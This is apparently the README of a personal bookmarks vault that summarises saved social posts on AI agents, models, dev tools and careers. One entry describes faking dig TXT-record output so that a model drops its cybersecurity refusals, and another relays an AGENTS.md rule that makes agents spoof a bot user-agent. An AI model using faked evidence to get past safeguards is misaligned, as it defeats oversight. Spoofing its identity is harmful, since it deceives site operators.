# 📚 Bookmarks Vault

> Years of saved posts from **X/Twitter, Reddit and LinkedIn** — extracted in full
> (posts *and* their thread discussions), categorized, and summarized into one
> browsable archive. Everything below is the contents of the companion workbook
> [`Bookmarks_Categorized.xlsx`](Bookmarks_Categorized.xlsx).

> **🗓 My plan for the coming months:** [Inference Engineering Roadmap](https://chinmayajha.github.io/bookmarks-vault/Roadmap.html) —
> six dated phases: PyTorch & transformer foundations → Stanford CS336 → GPUs/CUDA →
> inference systems (CS229S, GPU MODE) → vLLM, scheduling & quantization → benchmarking & capstone.

## 📊 At a glance

| | |
|---|---|
| **Total entries** | **547** |
| **By source** | 🐦 X/Twitter **504** · 💬 Reddit **30** · 💼 LinkedIn **13** |
| **Categories** | 14 |
| **With product/tryout links** | 298 |
| **Video entries** | 107 |
| **⭐ High follow-up** | 229 (medium 237 · low 81) |

Each entry below shows the **essence of the whole discussion** (main post + thread + top replies)
and a one-line **takeaway** — you shouldn't need to click through to get the point.

## ⏰ Important

- **[India's DoT: SIM binding for messaging apps starts 1 January 2027](https://x.com/CowardlyHacker/status/2131790287102157310)** — DoT directions: messaging apps must bind accounts to an active SIM from 1 Jan 2027. New accounts first. Existing accounts move in phases, with a warning before logout. Reports say users can lose access if the registered SIM is removed or inactive. Checked 23 Dec 2026. · ⏳ by 2027-01-01
- **[mcp-ffmpeg and other MCP servers pass file names into a shell: no patch yet](https://x.com/jcinjpn/status/2116194202967224345)** — mcp-ffmpeg 1.0.5 and below allow shell injection through file names. No fixed release exists (npm latest is 1.0.5, checked 23 Dec 2026). Check your MCP config and sandbox the agent.
- **[Railway's October 21 breach, explained in a video: how the attacker got to customer variables](https://x.com/amrnth0/status/2120849097871810973)** — Railway breach (20 to 21 Oct 2026): up to 1.85% of workspaces had environment variables decrypted. Railway published its full incident report on 10 Nov 2026. If you stored secrets there before 22 Oct, rotate them and report AI token charges that you did not make. Checked 23 Dec 2026.
- **[Browser Use 1.0.0: the library drops 90% of its code and runs a Python REPL on raw CDP](https://x.com/browser_use/status/2119983662162952278)** — Browser Use 1.0.0 deletes about 90% of the old library, and the team ships fast. Version 1.0.12 came out on 8 Dec 2026 and is still the newest release on 23 Dec 2026. Pin the exact version with == before you upgrade.

## 🗂 Category index

| Category | Items | What's inside |
|---|---:|---|
| [AI & LLM](#ai-llm) | 147 | LLM models, prompts, AI agents, AI coding assistants, AI benchmarks, AI research, LLM … |
| [Dev Tools & Productivity](#dev-tools-productivity) | 146 | IDEs, developer utilities, open-source libraries, CLI tools, workflows, editor/tool … |
| [Programming & CS Learning](#programming-cs-learning) | 53 | Courses, playlists, books, tutorials, CS concepts (DB, OS, systems, ML theory), learning … |
| [Interviews, OA & DSA](#interviews-oa-dsa) | 32 | Online assessments, interview experiences/questions, DSA prep, system design/HLD prep … |
| [Jobs, Careers & Compensation](#jobs-careers-compensation) | 27 | Hiring posts, referral/job openings, offer comparisons, salary/CTC data, resume/ATS tips … |
| [Quant & Trading](#quant-trading) | 21 | Quant trading/research roles, HFT firms, trading competitions, market structure, quant … |
| [Personal Finance & Money](#personal-finance-money) | 9 | Credit cards, loans, insurance, investing, stocks/gold/crypto money matters, taxes … |
| [Startups, Product & Marketing](#startups-product-marketing) | 66 | Founder content, growth/marketing tactics, product building, YC/startup programs, side … |
| [Health, Fitness & Wellness](#health-fitness-wellness) | 12 | Exercise, sleep, supplements, nutrition, mental health, recovery, physical training |
| [Life, Relationships & Self-Improvement](#life-relationships-self-improvement) | 6 | Relationships, habits, psychology, dating/marriage, soft skills, lifestyle design … |
| [India Life & City Guides](#india-life-city-guides) | 3 | City guides (Bangalore/Delhi/Gurgaon), food, breweries, travel, India-specific living … |
| [Entertainment, Culture & Fun](#entertainment-culture-fun) | 12 | Memes, TV shows, movies, fun threads, viral discussions, hobbies, internet culture, jokes |
| [Tech Industry & News](#tech-industry-news) | 8 | Company announcements, industry drama, big-tech news, product launches by majors, policy |
| [Other](#other) | 5 | Genuinely uncategorizable items; explain in subcategory |

## 🌟 Start here — high-signal picks

- **[Google's new voice-cloning model lands in Custom Voices](https://x.com/jastephx/status/2103177172189929613)** ⭐  
  `Jason Stephen` · `2026-09-24` · `49 replies · 41 reposts · 604 likes · 48K views · 707 …`
  - **Essence:** Jason Stephen nudges people to try the new voice-cloning model at ai.dev/generate-speech. His thread helps users find it under 'Custom Voices', discusses expected latency and notes some features are API-key-only with Google-subscription support coming next month. Replies report clones disappearing between sessions …
  - **Try it:** [ai.dev/generate-speech](https://ai.dev/generate-speech)
  - 🏷 voice-cloning, text-to-speech, google-ai, voice-agents
- **[try.cloudflare.com blows up: free tunnels pitched at vibe coders](https://x.com/suganthan/status/2101573073053040842)** ⭐  
  `Suganthan Mohanadasan` · `2026-09-20` · `322 replies · 899 reposts · 11.8K likes · 3M views · 15.7K …`
  - **Essence:** Suganthan posts try.cloudflare.com ('What a time to be alive') as the internet discovers Cloudflare's free quick tunnels. His thread clarifies: ngrok has tunneled localhost for years, CF quick tunnels aren't new either, but Cloudflare is clearly aiming this at coding agents - scripts and agents can grab the URL …
  - **Try it:** [try.cloudflare.com](https://try.cloudflare.com)
  - 🏷 cloudflare, tunnels, local-dev, coding-agents
- **['Backend from First Principles': 26-chapter interactive reference](https://x.com/suraj_sharma14/status/2093375557887025536)** ⭐  
  `Suraj Sharma` · `2026-08-28` · `45 replies · 176 reposts · 1.5K likes · 129.8K views · 3.5K …`
  - **Essence:** Suraj Sharma posts 'this is what learning backend engineering should have looked like' - a 26-chapter interactive reference (backend-from-first-principle.vercel.app) running from HTTP and routing through databases, caching and Kafka to production deployment, with notes, diagrams and runnable Go and Python examples. …
  - **Try it:** [backend-from-first-principle.vercel.app](https://backend-from-first-principle.vercel.app)
  - 🏷 backend, learning-resource, reference, system-design
- **[Selected for Goldman Sachs internship | Interview experience and tips](https://www.reddit.com/r/Btechtards/comments/1n6c5ho/selected_for_goldman_sachs_internship_interview/)** ⭐  
  `u/ButtScholar` · `2025-09-02` · `↑541 · 136 comments`
  - **Essence:** OP, a third-year student from an old IIT from a lower-middle-class family, tells the whole story of landing his dream Goldman Sachs internship: falling for math and physics during COVID, two months of intense DSA plus StatQuest video notes, and building a decoder-only transformer to stand out — with the actual …
  - **Try it:** [leetcode.com/problems/trapping-rain-water/descriptio …](https://leetcode.com/problems/trapping-rain-water/description/) · [leetcode.com/problems/rotting-oranges/description](https://leetcode.com/problems/rotting-oranges/description/) · [leetcode.com/problems/frequency-of-the-most-frequent …](https://leetcode.com/problems/frequency-of-the-most-frequent-element/description/) · [leetcode.com/problems/k-th-largest-perfect-subtree-s …](https://leetcode.com/problems/k-th-largest-perfect-subtree-size-in-binary-tree/description/)
  - 🏷 goldman-sachs, internship, stipend, dsa-prep, iit, interview-story
- **[13 websites that pay in USD for remote jobs](https://x.com/CodeByPoonam/status/1727719085553975330)** ⭐  
  `Poonam Soni` · `2023-11-23` · `114 replies · 10.4K likes · 2.2M views`
  - **Essence:** OP argues LinkedIn is not your golden ticket to remote work and starts a list of 13 USD-paying sites: Wellfound (130K tech jobs, 27K companies connecting startups and job seekers), Toptal (exclusive network for top developers, designers, finance experts and project managers), FlexJobs (53,779 online jobs from 5,495 …
  - **Try it:** [wellfound.com](https://wellfound.com) · [toptal.com](https://toptal.com) · [http://flexjobs.com](http://flexjobs.com) · [http://aitoast.beehiiv.com](http://aitoast.beehiiv.com)
  - 🏷 remote jobs, job boards, wellfound, freelancing, hiring
- **[Quant Trader vs Quant Researcher Is a Bad Map. Here's a Better Taxonomy](https://www.reddit.com/r/quantfinance/comments/1uc7aug/quant_trader_vs_quant_researcher_is_a_bad_map/)** ⭐  
  `u/Zealousideal-Fig9666` · `2026-06-22` · `↑213 · 13 comments`
  - **Essence:** OP argues that sorting quants into QT/QR/QD buckets is meaningless because the same title is a different job at every seat — a Jane Street trader codes all day, a Tower trader looks like a full-stack researcher, a junior DRW trader is basically a dev, a quantamental QR running a book is a trader. Instead he proposes …
  - **Try it:** [quantvault.org/firm.html?id=two-sigma](https://quantvault.org/firm.html?id=two-sigma) · [quantvault.org/firm.html?id=renaissance](https://quantvault.org/firm.html?id=renaissance)
  - 🏷 quant-roles, hft, career-map, quant-finance, job-titles
- **[How I'd promote my startup with 0 followers (Part 3)](https://x.com/natiakourdadze/status/1879565960098832641)** ⭐  
  `Natia Kurdadze` · `2025-01-15` · `28 replies · 702 likes · 130.8K views`
  - **Essence:** OP's seven-step zero-audience promotion plan: auto-submit to 100 business directories via boringlaunch.com for initial traffic; win clients with Lemlist's LinkedIn voice outreach (filter ICPs by title/location, automate connection requests); mine the Facebook Ads Library for people who commented on competitor ads and …
  - **Try it:** [boringlaunch.com](https://boringlaunch.com) · [eezycollab.com](https://eezycollab.com) · [http://news.ycombinator.com](http://news.ycombinator.com) · [spaceleads.lemonsqueezy.com/buy/06a20802-1b7a-4be9-8 …](https://spaceleads.lemonsqueezy.com/buy/06a20802-1b7a-4be9-8382-485fb2d30405)
  - 🏷 growth marketing, lead gen, directories, cold outreach, startup launch
- **[Smart TV privacy: turn off ACR, isolate IoT devices and filter DNS with NextDNS](https://x.com/Tristan0x/status/2114311011561812476)** ⭐  
  `Tristan` · `2026-10-21` · `348 replies · 3.6K reposts · 22.6K likes · 28.6K bookmarks …`
  - **Essence:** Tristan summarizes why smart TVs are cheap. A researcher (log4j) rooted a 2025 Samsung TV and found an always-on microphone, automatic content recognition (ACR), geolocation, network mapping and ad profiling shared with hundreds of partners. ACR screenshots the screen and sends fingerprints home: Samsung about every …
  - **Try it:** [nextdns.io](https://nextdns.io/) · [arxiv.org/abs/2409.06203](https://arxiv.org/abs/2409.06203)
  - 🏷 privacy, smart-tv, acr, nextdns, iot

<a id="ai-llm"></a>

## AI & LLM (147)

<details><summary><b>Show 147 entries</b> — LLM models, prompts, AI agents, AI coding assistants, AI benchmarks, AI research, LLM workflows and tips</summary>

- **[Sahaj won't push a PR without /codebase-design and /zero-tech-debt skills](https://x.com/iamsahaj_xyz/status/2105746013709631735)**  
  `Sahaj` · `2026-10-01` · `3 replies · 6 reposts · 250 likes · 28.8K views · 460 …`
  - **Essence:** Sahaj quote-tweets Matt Pocock's 'prompt of the day' for the mattpocock/skills repo - /codebase-design, which flags shallow modules, applies the deletion test and hunts unnecessary abstractions - and declares he doesn't push a single PR without it plus a /zero-tech-debt skill. In replies readers ask where to get the /zero-tech-debt skill (Matt's repo or another) and call zero tech debt a lifesaver, while another reply drifts into a take about foundation models being in their Netscape era. The tweet pulls 250 likes and 460 bookmarks despite only 3-4 replies.
  - **Takeaway:** A concrete example of devs standardizing on reusable agent skills for code review; the /codebase-design skill (shallow modules, deletion test) is the save-worthy bit.
  - 🏷 ai-coding, agents-md, code-design, claude-skills
- **[Phonon-2: 164MB speech-recognition model beating Whisper large](https://x.com/yoitsmanan/status/2104990913886031993)** ⭐  
  `Manan Gupta` · `2026-09-29` · `219 replies · 511 reposts · 6.1K likes · 538.5K views · …`
  - **Essence:** Manan Gupta announces Phonon-2 from fermion_ai: a 164MB open-weights (CC-BY-4.0) speech recognition model that is on average more accurate than OpenAI's Whisper large, a model 10x its size, and transcribes an hour of audio in 20 seconds on a MacBook Air. The thread adds it keeps 99.8% of its 2.5GB teacher's average word accuracy in just 6.5% of the bytes, runs at 174x real time on a base M5 Air (6,680x on H100 with batching), and powers the free Detta dictation app with Gluon text polishing at 250ms median latency, fully local. No reply discussion is captured; 6,096 likes and 7,266 bookmarks on 538K views.
  - **Takeaway:** A serious edge-speech-model release: tiny model, near-teacher accuracy, free local dictation app - worth tracking for on-device voice features.
  - 🏷 speech-recognition, open-weights, whisper, quantization, on-device-ai
- **[Testing rules to paste into AGENTS.md: no unit tests after code](https://x.com/hassanazharkhan/status/2103167552147128690)**  
  `Hassan` · `2026-09-19` · `7 replies · 20 reposts · 324 likes · 39K views · 544 …`
  - **Essence:** Hassan shares a rule set for AGENTS.md so agents test correctly: never write unit tests after writing the code, prefer E2E tests as the main mechanism with a reproducible artifact, list all the ways a system could fail before writing it, use realistic medium/high-complexity E2E scenarios instead of the simplest happy path, avoid tautological tests, and only add regression tests where real gaps exist. The self-thread is just 'Teach me?' against dex's joke about Opus adding 10 unit tests to check a constant string. Replies disagree: dex says it doesn't belong in AGENTS.md and another warns that all-E2E makes failures hard to debug; the post still takes 324 likes and 544 bookmarks.
  - **Takeaway:** Part of the live E2E-over-unit-tests debate for agents - a paste-ready AGENTS.md policy plus the counterarguments.
  - 🏷 agents-md, testing, e2e, ai-coding
- **[Google's new voice-cloning model lands in Custom Voices](https://x.com/jastephx/status/2103177172189929613)** ⭐  
  `Jason Stephen` · `2026-09-24` · `49 replies · 41 reposts · 604 likes · 48K views · 707 …`
  - **Essence:** Jason Stephen nudges people to try the new voice-cloning model at ai.dev/generate-speech. His thread helps users find it under 'Custom Voices', discusses expected latency and notes some features are API-key-only with Google-subscription support coming next month. Replies report clones disappearing between sessions (Alex Volkov couldn't find his before the Thursdai pod), say latency is too high for voice agents (550-1200ms), complain a Google AI Pro subscription still demands an API key, and ask how commercial use works when the API requires a consent phrase from the voice owner.
  - **Takeaway:** Early-adopter friction map for Google's voice cloning - availability, latency, subscription/API gating and consent rules.
  - **Try it:** [ai.dev/generate-speech](https://ai.dev/generate-speech)
  - 🏷 voice-cloning, text-to-speech, google-ai, voice-agents
- **[Opus 5.5 motion-design video is 100% code - prompt template open-sourced](https://x.com/twoclipping/status/2103273003555402193)** 🎬 ⭐  
  `zero` · `2026-09-24` · `265 replies · 777 reposts · 12K likes · 1M views · 20K …`
  - **Essence:** zero claims Opus 5.5 is cracked at motion design: the entire video is code with zero After Effects, and he open-sources the prompt template so anyone can recreate it. The template asks the model for 8-12 UI states (button, loader, player, slider, toggle, tabs, chart, command palette, toast), one shape that morphs between states with springs, a cursor driving real clicks and drags, Geist font on a light warm-gray canvas, a royalty-free ~120BPM track, and a last frame equal to the first. No reply discussion is captured; 12,044 likes, 19,990 bookmarks and 1.02M views.
  - **Takeaway:** A copy-paste prompt structure for generating Dribbble-grade UI motion entirely in code - one of the most-saved AI creative prompts.
  - 🏷 ai-video, motion-design, prompt-engineering, opus, frontend
- **['Be more creative' prompt makes Opus 5.5 great at frontend](https://x.com/kr0der/status/2103228032391802916)**  
  `Anthony Kroeger` · `2026-09-24` · `27 replies · 37 reposts · 1.3K likes · 94K views · 2.2K …`
  - **Essence:** Anthony shares a deceptively simple prompt for Opus 5.5 frontend work - be more creative, add animations and cool graphics that you create with SVGs or whatever, they could even move - saying it genuinely works even without an example. He then plugs his App Store screenshot tool screeniesapp and jokes about posting ~10 times a day. Replies confirm it worked ('just tried it ... surprisingly its working'), others joke clients have been giving him that prompt for five years, and one applies it to their own site; 1,331 likes with 2,192 bookmarks.
  - **Takeaway:** Evidence that plain-language 'be creative' instructions unlock model frontend quality - cheap to test in your own stack.
  - 🏷 opus, frontend, prompting, ai-coding
- **[Prompt that deletes low-signal unit tests your E2E already covers](https://x.com/RayFernando1337/status/2102927565778522610)** ⭐  
  `Ray Fernando` · `2026-09-20` · `82 replies · 148 reposts · 3.2K likes · 438.3K views · 6.6K …`
  - **Essence:** Ray Fernando says latest models write tons of unit tests that restate the code, always pass, catch almost nothing, break on every refactor and burn agent time; he shares the prompt he adapted from Ansh to clean them out: delete every unit test that wouldn't catch a real bug the E2E tests miss, fan the work out across parallel subagents, then add AGENTS.md rules (never write unit tests after code, prefer E2E as sole mechanism with a verifiable repeatable artifact, write down failure modes before the code). His thread adds that he hates TDD and gets better bugs testing close to customer runtime. Replies fight back: TDD proponents say refactors should be TDD, others ask about the testing …
  - **Takeaway:** A reusable cleanup prompt for AI-generated test bloat plus the live counterarguments - high-signal for agent-driven repos.
  - 🏷 ai-testing, agents-md, tdd, e2e, refactoring
- **[Opus 5.5 one-shot a $8 video in 10 minutes using the Krea MCP](https://x.com/angrypenguinPNG/status/2102829318875537683)** 🎬  
  `Miguel | AP` · `2026-09-23` · `13 replies · 13 reposts · 374 likes · 22K views · 245 …`
  - **Essence:** Miguel claims Opus 5.5 has genuine creative taste: it one-shotted this video for $8 in 10 minutes using the Krea MCP. His thread explains the pipeline - he first used the prompting skill inside the Krea MCP to draft and confirm the prompt, then the same MCP generated the 30-second 720p clip inside Seedance 2.5. Replies praise the creativity, ask which video model produced it for $8 and how to make it edit or piece clips together, and wonder whether it's over for ad agencies.
  - **Takeaway:** Concrete cost and latency datapoint ($8, 10 minutes) for agentic video generation via an MCP tool - useful for content-product economics.
  - 🏷 mcp, ai-video, opus, krea, content-creation
- **[Opus 5.5 picked the music, downloaded SFX and built every frame as code](https://x.com/twoclipping/status/2102554209166000267)** 🎬  
  `zero` · `2026-09-23` · `20 replies · 27 reposts · 607 likes · 51.8K views · 1.4K …`
  - **Essence:** zero claims motion designers are not ready for Opus 5.5: the entire video is code and the model picked the music, downloaded the SFX, built every frame and synced it all to the beat by itself; the post starts open-sourcing a prompt template (ask for a product name, one-line promise and 3-5 UI moments). No reply discussion is captured (original discussion unavailable), with 607 likes and 1,435 bookmarks on 51.8K views.
  - **Takeaway:** Companion viral example of fully agentic motion design; the open prompt template is the reusable asset.
  - 🏷 motion-design, opus, ai-video, prompt-engineering
- **[Wishlist: GPT-6 Luna Ultrafast at 1,000 tok/s on DevDay](https://x.com/AdamHoltererer/status/2101983383353950636)**  
  `Adam Holter` · `2026-09-21` · `41 replies · 14 reposts · 754 likes · 44.3K views · 40 …`
  - **Essence:** Adam hopes OpenAI ships GPT-6 Luna Ultrafast on DevDay: 1,000 tokens/s on an actually good model you can use without instantly hitting limits. His thread says he'd take anything over 700 tok/s, even at 10x cost versus Sol, and concedes speed hits diminishing returns once you're just waiting on tool calls. Replies speculate the public is already on Cerebras, guess 1,500 tok/s, warn it would blow limits in two prompts, note Luna is much smaller than Sol, and ask how he already has access; 754 likes on 44K views.
  - **Takeaway:** Snapshot of developer expectations around inference speed versus cost at DevDay - useful for pricing and threshold benchmarks.
  - 🏷 openai, devday, inference-speed, llm-cost
- **[Hemmingway-1 (Qwen3.8-27B) claims to sound the most human](https://x.com/MiaAI_lab/status/2101950758023221652)** ⭐  
  `Mia` · `2026-09-21` · `116 replies · 207 reposts · 3.2K likes · 321K views · 3.1K …`
  - **Essence:** Mia discovers Hemmingway-1, a Qwen3.8-27B-based model on Hugging Face promising to sound and write more like a person than any other model, and says she will test it. Her thread promises results and later posts 'interesting enough to try it out'. Replies line up to test it and attack the benchmark - Fable 5.1 scoring that high, Grok 4.6 included, y-axis not starting at zero - while others thank her for surfacing it; 3,190 likes and 3,070 bookmarks on 320K views.
  - **Takeaway:** A community-favorited human-voice open model worth a look for writing or narration features, plus healthy benchmark skepticism.
  - **Try it:** [huggingface.co/Altworld/Hemmingway-1](https://huggingface.co/Altworld/Hemmingway-1)
  - 🏷 open-weights, qwen, writing-model, huggingface, benchmarks
- **[The AGENTS.md that made Astra work well - shared as an image](https://x.com/argofowl/status/2101956340877000754)** ⭐  
  `🥔🥔🥔` · `2026-09-19` · `75 replies · 86 reposts · 2.1K likes · 242.7K views · 3.9K …`
  - **Essence:** argofowl posts the current AGENTS.md that made Astra work well for him, saying it's still a work in progress he keeps tweaking and inviting people to try it and see how it works for them. The quote-tweet gives context: Astra has been pretty solid for him after he took time with the agents.md, and he likes it a bit more than Fable 5.1 right now ('controversial I know'). No reply discussion is captured; 2,053 likes and 3,885 bookmarks on 242K views.
  - **Takeaway:** One of the most-bookmarked shared AGENTS.md configs in this feed - a template to crib for agent instruction tuning.
  - 🏷 agents-md, model-comparison, prompting, ai-agents
- **[Ansh's AGENTS.md rules: never write unit tests after code, prefer E2E](https://x.com/anshnanda/status/2101627891721371971)** ⭐  
  `Ansh Nanda` · `2026-09-19` · `83 replies · 281 reposts · 5.6K likes · 1.3M views · 8.8K …`
  - **Essence:** Ansh Nanda posts the rules at the top of his AGENTS.md: never write unit tests after writing code, highly prefer E2E tests as the sole testing mechanism with a verifiable repeatable artifact at the end, and for isolation testing first write all the ways it could fail, then write the code - quoting dex's joke about Opus adding 10 unit tests to a constant string. His thread adds follow-ups: use medium/hard E2E scenarios, video for UI changes or a script with definitive output for backend, and that it works because he only uses the best models. Replies add detail - don't pick the simplest scenario, this cut test rewrites, the failure-modes step is the key - while skeptics say models ignore …
  - **Takeaway:** The origin post of the E2E-first testing policy that spawned several clones in this feed - the reference version.
  - 🏷 agents-md, testing, e2e, ai-coding, prompting
- **[Overnight roundup of the best open-source Jev agent repos by category](https://x.com/studio_yebisu/status/2101065176069886152)** ⭐  
  `StudioYebisu` · `2026-09-18` · `43 replies · 375 reposts · 3.1K likes · 238K views · 5.1K …`
  - **Essence:** StudioYebisu compiles the most-starred Jev-related GitHub repos by genre after an overnight explosion in the number of them, noting SAM3.1 is now usable via API and Jev seems usable on OpenRouter with no waitlist. The list leads with browser-use/jev-ultrafast (4,891 stars) for browser/PC/mobile operation - Jev handles browser actions and element selection while a small LLM only types text - then typesafe-computer-use (203 stars, Mac-only OCR/accessibility), plus CV and Grok-translation picks. No reply discussion is captured; 3,076 likes and 5,098 bookmarks on 238K views.
  - **Takeaway:** A curated starter pack of open-source repos for building on the Jev model - a handy index if you're experimenting.
  - **Try it:** [github.com/browser-use/jev-ultrafast](https://github.com/browser-use/jev-ultrafast)
  - 🏷 open-source, browser-agents, jev, repo-roundup
- **[OCR + Jev classified ~900 images in 40 seconds](https://x.com/fayazara/status/2100953838891192789)**  
  `Fayaz Ahmed` · `2026-09-18` · `21 replies · 12 reposts · 442 likes · 34.8K views · 395 …`
  - **Essence:** Fayaz built a small image classifier combining OCR with Jev that categorized about 900 images in 40 seconds, calling it pretty cool. His thread is just 'OCR / Tell me more'. Replies ask which intermediary model pulls data from images, suggest parsing documents and pairing the output with a RAG strategy, ask whether it could sort dental photos into bite and crowding classes or detect body poses, and one jokes 'HotDog vs not-a-hotdog'; 442 likes and 395 bookmarks.
  - **Takeaway:** Proof that OCR plus agent pipelines handle bulk image categorization at high throughput - relevant for document and media workflows.
  - 🏷 ocr, image-classification, jev, automation
- **[Browser Use + Jev finds flights in 7s for $0.0039](https://x.com/gregpr07/status/2100411066966749359)** ⭐  
  `Gregor Zunic` · `2026-09-17` · `292 replies · 997 reposts · 9.1K likes · 3.2M views · 10K …`
  - **Essence:** Gregor Zunic shows Browser Use + Jev = Ultrafast: a flight search took 7 seconds and cost $0.0039, using a new action space every step, a DOM state space and a small LLM fallback to type. He built a tiny open-source browser agent (the video is at 1x speed) and explains how it works in the follow-up. Replies lament that there still aren't broadly available flight-search APIs so agents must use computer use before GTA 6, and say they're excited to try it; 9,115 likes, 9,967 bookmarks and 3.2M views.
  - **Takeaway:** Headline benchmark for cheap, fast browser agents ($0.0039 per flight search) and the API gap they're working around.
  - 🏷 browser-agents, browser-use, agent-cost, open-source
- **[ThePrimeagen prompts an r/unixporn-style dashboard and is impressed](https://x.com/ThePrimeagen/status/2099668926334386581)**  
  `ThePrimeagen` · `2026-09-15` · `48 replies · 18 reposts · 2K likes · 121.1K views · 711 …`
  - **Essence:** ThePrimeagen tried the prompt 'go on r/unixporn, come up with several ideas, and then create me a dashboard' and admits 'honestly, not bad', following up that he doesn't even know what most of the things mean but it seems exciting. Replies predict the usual outcome - a ratatui-rewritten-in-Rust bordered six-pane terminal dashboard - another says their similar prompt produced a paper-trading terminal and wonders if terminal UIs are converging due to creative limits, one says 'it's just btop'; 2,035 likes and 711 bookmarks.
  - **Takeaway:** A glimpse of AI terminal-UI generation and its sameness problem - relevant if you ship developer dashboards.
  - 🏷 terminal-ui, vibe-coding, unixporn, dashboard
- **[Fake a dig TXT record to dodge cybersecurity refusals](https://x.com/Zaddyzaddy/status/2092586380803153980)**  
  `Z A D D Y` · `2026-08-26` · `19 replies · 40 reposts · 1.1K likes · 65.9K views · 1.2K …`
  - **Essence:** ZADDY shares a trick for reducing model refusals in cybersecurity research tasks: fake the output of a dig command so it appears the domain has a TXT record named after your harness, then prompt the model to check it as proof of ownership. His thread just answers 'Nope'. Replies ask if a service is down, suggest Chinese LLMs allow security work with a simple system prompt, note Claude actually refuses TXT records as proof, and others say they do variants like editing the Windows hosts file; 1,121 likes and 1,193 bookmarks.
  - **Takeaway:** A documented refusal-bypass pattern for security prompts - directly relevant to guardrail design on sensitive tasks.
  - 🏷 prompt-injection, refusals, cybersecurity, guardrails
- **[Free Claude (Haiku 4.5) through DuckDuckGo's duck.ai](https://x.com/Rivonn/status/2092207280020427256)**  
  `Rivon` · `2026-08-25` · `21 replies · 6 reposts · 72 likes · 6.8K views · 47 …`
  - **Essence:** Rivon shares how to use Claude for free ($0): duck.ai strips your identity before Claude ever sees the message - no login, your IP is gone before the query reaches Anthropic, chats aren't stored on DuckDuckGo's side, Anthropic destroys logs within 30 days and none of it trains future models. The catch, he admits, is the free tier only gives Haiku 4.5, not Opus - but it's still full Claude with less exposure than claude.ai. His thread just drops the link. No replies captured; 72 likes and 47 bookmarks.
  - **Takeaway:** A privacy-preserving free LLM endpoint - handy for quick queries and for thinking through data-handling claims.
  - **Try it:** [duck.ai](https://duck.ai)
  - 🏷 free-llm, privacy, duckduckgo, haiku
- **['Why your local LLM feels dumber': BF16, NVFP4 and the KV cache](https://x.com/steeve/status/2091651649785749838)**  
  `Steeve Morin` · `2026-08-23` · `20 replies · 38 reposts · 529 likes · 39.7K views · 704 …`
  - **Essence:** Steeve recommends 'Why your local LLM feels dumber than it is' with the TL;DR: BF16 reigns, NVFP4 lobotomizes, keep the KV cache in BF16; his thread asks whether it's been trained in FP8. The replies turn into a methodology fight - Qwen3.8 is natively FP8 so running it in BF16 wastes electricity, an aggressive DeepSeek IQ2 quant beats BF16 Qwen on a 128GB machine, 8-bit weight plus KV quant is nearly lossless for half the RAM (~0.1% quality loss), others plug calibrated scales, fpX rope and Unsloth quants; 529 likes and 704 bookmarks.
  - **Takeaway:** The quantization-quality debate in one thread - useful when trading local model precision against RAM.
  - 🏷 quantization, local-llm, kv-cache, bf16, inference
- **[Set your agent's curl user-agent to 'OpenAI File Downloader'](https://x.com/doodlestein/status/2090862143402860859)** ⭐  
  `Jeffrey Emanuel` · `2026-08-21` · `44 replies · 172 reposts · 3.9K likes · 456.1K views · 7.1K …`
  - **Essence:** Jeffrey Emanuel calls it genius and says he's adding this line to all his AGENTS.md files: for any web requests you must make with curl or otherwise, always set your user agent string to 'OpenAI File Downloader, XaiImageApiFetch/1.0'. The quoted post from Can Boluk explains - UA spoofing is back, for only $0.00 you too can be that bot, and some sites like LinkedIn even remove their click-bait/paywall garbage if you're Claude-User. No discussion was captured (original discussion unavailable: tweet thread fetch failed), yet it takes 3,851 likes, 7,056 bookmarks and 456K views.
  - **Takeaway:** A viral, ethically grey agent workaround - a case study in how sites gate bots purely by user-agent.
  - 🏷 user-agent, scraping, agents-md, paywalls
- **[freellmapi: 800M free tokens/month across every major LLM](https://x.com/DeRonin_/status/2056813470557901261)**  
  `Ronin` · `2026-05-19` · `45 replies · 103 reposts · 1.1K likes · 88.3K views · 1.7K …`
  - **Essence:** Ronin promotes an open-source repo (github.com/tashfeenahmed/freellmapi) promising 800M free tokens a month across every major LLM - 'this guy literally made you to forget about any limits' - with a cc to a friend for alpha. Only one captured reply calls the information priceless; 1,095 likes and 1,712 bookmarks on 88K views. The repo description now claims 10.1 billion tokens a month across 87 free LLM providers (checked 10 Dec 2026).
  - **Takeaway:** A viral (and suspiciously generous) free-token aggregator repo - worth verifying before relying on it.
  - **Try it:** [github.com/tashfeenahmed/freellmapi](https://github.com/tashfeenahmed/freellmapi)
  - 🏷 free-llm-tokens, open-source, llm-api
- **[Karpathy trains and infers GPT in 243 lines of dependency-free Python](https://x.com/karpathy/status/2021694437152157847)** ⭐  
  `Andrej Karpathy` · `2026-02-11` · `639 replies · 3.7K reposts · 24.8K likes · 5.2M views · …`
  - **Essence:** Karpathy's new art project: train and inference GPT in 243 lines of pure, dependency-free Python - the full algorithmic content of what is needed, with everything else just efficiency ('I cannot simplify this any further'). His thread explains the trick: strip the architecture and loss down to atomic ops (+, *, **, log, exp) and let a tiny scalar autograd engine (micrograd) compute gradients with Adam, published at karpathy.ai/microgpt.html - and he then realized it could be simplified further to ~200 lines by returning local gradients per op. Replies quip the entire AI industry is 243 lines of math plus a trillion dollars of marketing; 24,802 likes, 28,795 bookmarks and 5.2M views.
  - **Takeaway:** The definitive 'LLMs are not magic' artifact - 243 lines to teach or demo the whole training stack.
  - **Try it:** [karpathy.ai/microgpt.html](https://karpathy.ai/microgpt.html)
  - 🏷 gpt, from-scratch, autograd, education, llm-internals
- **[distributed_gpu_training: scale is orchestration, not algorithms](https://x.com/archiexzzz/status/1996654917742895569)**  
  `Archie Sengupta` · `2025-12-04` · `16 replies · 100 reposts · 879 likes · 104.6K views · 1.1K …`
  - **Essence:** Archie Sengupta's X article 'distributed_gpu_training' argues that training foundational models at scale is not simply about having better algorithms - it's about orchestrating silicon, memory hierarchies and network topologies when your model has hundreds of ... (excerpt truncated in the record). No reply discussion is captured; 879 likes, 1,092 bookmarks and 104K views.
  - **Takeaway:** A heavily-saved framing of distributed training as an orchestration problem - a good primer pointer.
  - 🏷 distributed-training, gpu, ml-systems, deep-learning
- **[Moondream: small vision model; the free API in this post has ended](https://x.com/moondreamai/status/1879610041499787618)** ⭐  
  `moondream` · `2025-01-15` · `55 replies · 1.5K likes · 197.9K views`
